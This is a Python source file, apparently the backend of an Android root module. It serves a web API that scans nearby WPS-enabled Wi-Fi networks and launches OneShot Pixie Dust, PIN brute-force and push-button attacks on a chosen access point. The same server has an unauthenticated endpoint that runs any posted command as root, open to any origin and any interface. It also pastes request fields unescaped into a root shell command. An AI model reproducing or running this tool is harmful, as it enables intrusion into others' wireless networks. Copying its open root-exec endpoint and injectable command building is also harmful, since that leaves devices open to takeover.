#!/data/data/com.termux/files/usr/bin/python3
import http.server, socketserver, subprocess, json, os, signal, sys

PORT = 8081
ONESHOT_DIR = "/data/adb/oneshot-extended"
WEBROOT = "/data/adb/modules/oneshot-extended/webroot"
running = {}

class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path in ['/','/index.html']: self.serve(f'{WEBROOT}/index.html')
        elif self.path == '/api/status': self.j({'success':True,'root':True})
        elif self.path == '/api/networks': self.j(self.scan())
        else: self.send_error(404)
    def do_POST(self):
        l = int(self.headers.get('Content-Length',0))
        d = json.loads(self.rfile.read(l).decode()) if l else {}
        if self.path == '/api/attack': self.j(self.atk(d))
        elif self.path == '/api/stop': self.j(self.stop_atk())
        elif self.path == '/api/exec': self.j(self.ex(d.get('cmd','')))
        else: self.send_error(404)
    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin','*')
        self.send_header('Access-Control-Allow-Methods','GET,POST,OPTIONS')
        self.send_header('Access-Control-Allow-Headers','Content-Type')
        self.end_headers()
    def j(self,d):
        self.send_response(200)
        self.send_header('Content-type','application/json')
        self.send_header('Access-Control-Allow-Origin','*')
        self.end_headers()
        self.wfile.write(json.dumps(d).encode())
    def serve(self,p):
        try:
            with open(p,'rb') as f:
                self.send_response(200)
                self.send_header('Content-type','text/html')
                self.send_header('Access-Control-Allow-Origin','*')
                self.wfile.write(f.read())
        except: self.send_error(404)
    def ex(self,c):
        try:
            r = subprocess.run(['su','-c',c], capture_output=True, text=True, timeout=60)
            return {'success':True,'stdout':r.stdout,'stderr':r.stderr,'errno':r.returncode}
        except Exception as e: return {'success':False,'error':str(e)}
    def scan(self):
        try:
            subprocess.run(['su','-c','cmd wifi start-scan'], capture_output=True, timeout=10)
            import time; time.sleep(5)
            r = subprocess.run(['su','-c','cmd wifi list-scan-results'], capture_output=True, text=True, timeout=10)
            nets,seen = [],set()
            for ln in r.stdout.strip().split('\n')[1:]:
                p = ln.split()
                if len(p)<6: continue
                b = p[0].upper()
                if b in seen or b=='00:00:00:00:00:00': continue
                try: age=float(p[3])
                except: age=999
                if age>10: continue
                fl = ' '.join(x for x in p[4:] if x.startswith('['))
                if 'WPS' not in fl: continue
                ss = ' '.join(x for x in p[4:] if not x.startswith('[')) or 'Hidden'
                f = int(p[1])
                ch = str((f-2412)//5+1) if 2412<=f<=2484 else str((f-5000)//5) if 5000<=f<=5900 else '?'
                seen.add(b)
                nets.append({'bssid':b,'essid':ss,'channel':ch,'rssi':p[2],'wps_locked':'Yes'})
            nets.sort(key=lambda x:int(x['rssi']) if x['rssi'].lstrip('-').isdigit() else -100, reverse=True)
            return {'success':True,'networks':nets[:30]}
        except Exception as e: return {'success':False,'error':str(e),'networks':[]}
    def atk(self,d):
        b = d.get('bssid','')
        if not b: return {'success':False,'error':'No BSSID'}
        c = f'{ONESHOT_DIR}/run-root.sh -i {d.get("interface","wlan0")} -b {b}'
        if d.get('type')=='pixie': c+=' -K'
        elif d.get('type')=='bruteforce':
            c+=' --bruteforce'
            if d.get('pin'): c+=f' -p {d["pin"]}'
        elif d.get('type')=='pbc': c+=' --pbc'
        try:
            pr = subprocess.Popen(['su','-c',c], stdout=subprocess.PIPE, stderr=subprocess.PIPE, preexec_fn=os.setsid)
            running['atk']=pr
            o,e = pr.communicate(timeout=300)
            return {'success':pr.returncode==0,'output':o.decode(),'error':e.decode(),'errno':pr.returncode}
        except subprocess.TimeoutExpired: return {'success':False,'error':'Timeout'}
        except Exception as e: return {'success':False,'error':str(e)}
    def stop_atk(self):
        if 'atk' in running:
            try: os.killpg(os.getpgid(running['atk'].pid),signal.SIGTERM); del running['atk']; return {'success':True}
            except: pass
        return {'success':False}
    def log_message(self,*a): pass

if __name__=="__main__":
    socketserver.TCPServer.allow_reuse_address=True
    with socketserver.TCPServer(("",PORT),H) as h:
        print(f"Server at http://localhost:{PORT}"); sys.stdout.flush(); h.serve_forever()
